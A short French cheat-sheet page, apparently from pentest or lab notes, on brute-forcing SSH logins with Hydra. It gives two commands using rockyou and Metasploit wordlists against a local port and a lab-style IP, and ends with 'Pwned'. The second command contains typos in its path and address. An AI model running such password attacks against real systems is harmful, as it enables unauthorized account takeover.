---
icon: terminal
---

# SSH - Attaque par force brute

1. Lancez une attaque par force brute avec **Hydra** :

```bash
hydra -l jordan -P /chemin/vers/wordlists/rockyou.txt ssh://127.0.0.1 -s 2222 -t 15
```

2. Pwned : )

<figure><img src="../../.gitbook/assets/Pasted image 20230809191938.png" alt=""><figcaption></figcaption></figure>

**Attaque par force brute SSH**

{% code overflow="wrap" %}
```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt -P /usr/share/metasploit-frameword/data/wordlists/unix_passwords.txt 10.10.10.10. -t 4 ssh
```
{% endcode %}
